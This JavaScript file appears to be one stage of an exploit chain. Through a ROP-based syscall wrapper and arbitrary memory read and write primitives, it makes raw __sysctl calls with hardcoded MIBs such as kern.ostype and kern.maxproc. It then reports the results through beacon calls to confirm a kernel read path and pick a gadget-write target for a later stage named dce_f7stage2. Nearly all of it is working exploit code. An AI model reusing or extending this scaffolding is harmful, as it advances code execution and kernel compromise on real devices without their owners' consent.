// DIAGNOSTIC (read-only): confirm the 4-arg __sysctl read path works with HARDCODED static MIBs (no
// name2oid — that needs a 6-arg call whose arg6 the ROP wrapper appears to drop, which produced a
// garbage MIB in dce_sysctl_rw). Classic static OIDs: kern.ostype[1,1], kern.osrelease[1,2],
// kern.maxproc[1,6](int), kern.ostype confirms the read path + reveals ostype's bytes (a benign string
// global = ideal gadget-write verification target). If these return sane values, the read path is fine
// and dce_f7stage2 just needs a static-OID target + hardcoded MIB. Pure reads, non-destructive. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS___SYSCTL = 0xca;
let st = null;

function mkmib(a, b) { const m = malloc(8); write32(m + 0, a); write32(m + 4, b); return m; }

function poc_run() {
  const backing = native_context.stage.backing;

  const ostype = mkmib(1, 1);      // kern.ostype (string)
  const osrel = mkmib(1, 2);       // kern.osrelease (string)
  const maxproc = mkmib(1, 6);     // kern.maxproc (int)

  const b1 = malloc(64); for (let i = 0; i < 64; i += 8) write64(b1 + i, 0n);
  const l1 = malloc(8); write64(l1, 64n);
  const b2 = malloc(64); for (let i = 0; i < 64; i += 8) write64(b2 + i, 0n);
  const l2 = malloc(8); write64(l2, 64n);
  const b3 = malloc(8); write64(b3, 0n);
  const l3 = malloc(8); write64(l3, 8n);

  st = { backing, b1_off: b1 - backing, l1_off: l1 - backing, b2_off: b2 - backing, l2_off: l2 - backing, b3_off: b3 - backing, l3_off: l3 - backing };

  const r1 = poc_syscall(SYS___SYSCTL, [ostype, 2, b1, l1, 0, 0]);
  const r2 = poc_syscall(SYS___SYSCTL, [osrel, 2, b2, l2, 0, 0]);
  const r3 = poc_syscall(SYS___SYSCTL, [maxproc, 2, b3, l3, 0, 0]);
  st.r1 = 1; st.r2 = 2; st.r3 = 3;
  return [r1, r2, r3];
}

function poc_main() {
  if (!st) { beacon('SCRD', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const str = (off, n) => { let s = ''; for (let i = 0; i < n; i++) { const c = stage_view.getUint8(off + i); if (c === 0) break; s += String.fromCharCode(c); } return s; };
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  beacon('SCRD', `ostype: ret=${slot(st.r1)} oldlen=0x${q(st.l1_off).toString(16)} val="${str(st.b1_off, 48)}"`);
  flush_beacons();
  beacon('SCRD', `osrelease: ret=${slot(st.r2)} oldlen=0x${q(st.l2_off).toString(16)} val="${str(st.b2_off, 48)}"`);
  flush_beacons();
  beacon('SCRD', `maxproc: ret=${slot(st.r3)} oldlen=0x${q(st.l3_off).toString(16)} val=0x${q(st.b3_off).toString(16)}`);
  flush_beacons();
  const ok = slot(st.r1) === 0 && str(st.b1_off, 48).length > 0;
  beacon('SCRD', `VERDICT ${ok ? 'READ PATH WORKS (hardcoded static MIB). Switch dce_f7stage2 to a static-OID target (e.g. kern.ostype global) + hardcoded MIB; no name2oid.' : 'read path still failing with a known-good MIB — deeper __sysctl issue; inspect ret/oldlen.'}`);
  flush_beacons();
}
